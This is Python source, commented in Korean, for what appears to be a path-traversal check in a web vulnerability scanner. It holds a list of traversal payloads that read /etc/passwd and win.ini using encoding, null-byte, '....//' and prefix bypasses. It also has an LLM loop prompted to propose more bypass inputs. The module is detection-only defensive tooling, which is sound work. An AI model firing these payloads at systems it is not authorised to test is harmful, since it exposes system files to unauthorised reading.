"""파일 다운로드 / 경로 조작 점검 (FD). 탐지만.

file 타입 파라미터에 "상위 경로로 올라가 시스템 파일을 가리키는" 값을 넣어 보고,
원래 응답에는 없던 그 파일의 고유 문자열이 나타나는지 본다.
읽기 전용 파일만 대상으로 하고, 내용을 서버 밖으로 보내거나 파일을 바꾸지 않는다.
"""

from .. import llm_assist, oracle
from ..base import Check, Context, Finding, Target
from ..request import send

# 각 시스템 파일을 가리키는 입력 변형.
#   - 상위로 올라가는 깊이를 넉넉히 둔다 (웹 루트 위치를 모르므로)
#   - 서버가 ../ 를 한 번 지우는 경우를 대비한 변형, URL 인코딩 변형 포함
#   - httpx 가 값을 자동으로 URL 인코딩하므로 여기서는 평문/인코딩을 섞어 둔다
UP = "../" * 8
PAYLOADS = [
    UP + "etc/passwd",
    "/" + "etc/passwd",
    "....//" * 8 + "etc/passwd",          # ../ 한 번 제거 방어 우회
    UP.replace("/", "%2f") + "etc%2fpasswd",
    UP + "etc/passwd%00",                  # 널바이트 (구형 PHP 확장자 강제 우회)
    # 파일명이 특정 접두사(file 등)로 시작해야 하는 필터 우회: 접두사 뒤에 상위 경로
    "file" + UP + "etc/passwd",
    "..\\" * 8 + "windows\\win.ini",
    "/" + "windows/win.ini",
]


class PathTraversal(Check):
    code = "FD"
    proof_kind = "content"
    unit = "param"

    def run(self, ctx: Context, target: Target) -> list[Finding]:
        base = send(ctx, target.endpoint, {}).text  # 원래 값 그대로

        for payload in PAYLOADS:
            finding = self._attempt(ctx, target, base, payload, by="규칙").finding
            if finding:
                return [finding]

        # 규칙 변형이 다 막혔으면 LLM 공격 루프 (인코딩·접두사 우회를 여러 회차 제안).
        # 판정은 그대로 disclosed_files 오라클(결정적). 가리키는 파일은 허용 목록이 아는 것으로 고정된다.
        campaign = llm_assist.Campaign(
            goal=("경로 조작(파일 다운로드)을 점검 중이다. 입력이 파일 경로에 쓰이면 상위 폴더로 "
                  "올라가 시스템 파일을 읽을 수 있다."),
            rules=(
                "  - 읽기 전용 시스템 파일만 가리켜라: 리눅스는 etc/passwd, 윈도우는 windows/win.ini.\n"
                "  - 파일을 쓰거나·지우거나, 명령을 실행하는 입력은 절대 쓰지 마라.\n"
                "  - 허용 글자: 영문·숫자와 . / \\ _ - % 그리고 %00(널바이트)뿐. "
                "공백·; | & ` $ ( ) 따옴표가 있으면 버려진다.\n"
                "  - ../ 깊이·인코딩(%2f·%2e·%5c)·접두사(file…)·....// 같은 필터 우회를 섞어라.\n"),
            is_safe=llm_assist.path_points_to_known_file,
            attempt=lambda value: self._attempt(ctx, target, base, value, by="LLM 제안"),
        )
        ctx.family = "LLM 제안"
        try:
            finding = llm_assist.attack_loop(
                ctx, campaign, param=target.param.name,
                sample=target.param.sample_value or "", blocked_resp=base, tried=list(PAYLOADS))
        finally:
            ctx.family = "규칙"
        return [finding] if finding else []

    def _attempt(self, ctx: Context, target: Target, base: str, value: str, by: str) -> "llm_assist.Attempt":
        """경로 입력 하나를 보내 파일 고유 문자열이 나타나는지 본다 (규칙·LLM 공용)."""
        try:
            resp = send(ctx, target.endpoint, {target.param.name: value})
        except Exception as e:
            return llm_assist.Attempt(feedback=f"보내지 못함: {e}")
        disclosed = oracle.disclosed_files(base, resp.text)
        if disclosed:
            suffix = "  (제안: LLM)" if by == "LLM 제안" else ""
            return llm_assist.Attempt(finding=self.finding(
                target,
                title=f"경로 조작 — {disclosed[0]} 노출",
                evidence=f"보낸 값: {value}{suffix}\n원래 응답에는 없던 {disclosed[0]} 의 고유 문자열이 응답에 나타남",
                url=str(resp.url),
            ))
        return llm_assist.Attempt(feedback="시스템 파일 고유 문자열이 응답에 없음 (경로가 막혔거나 다른 파일)")
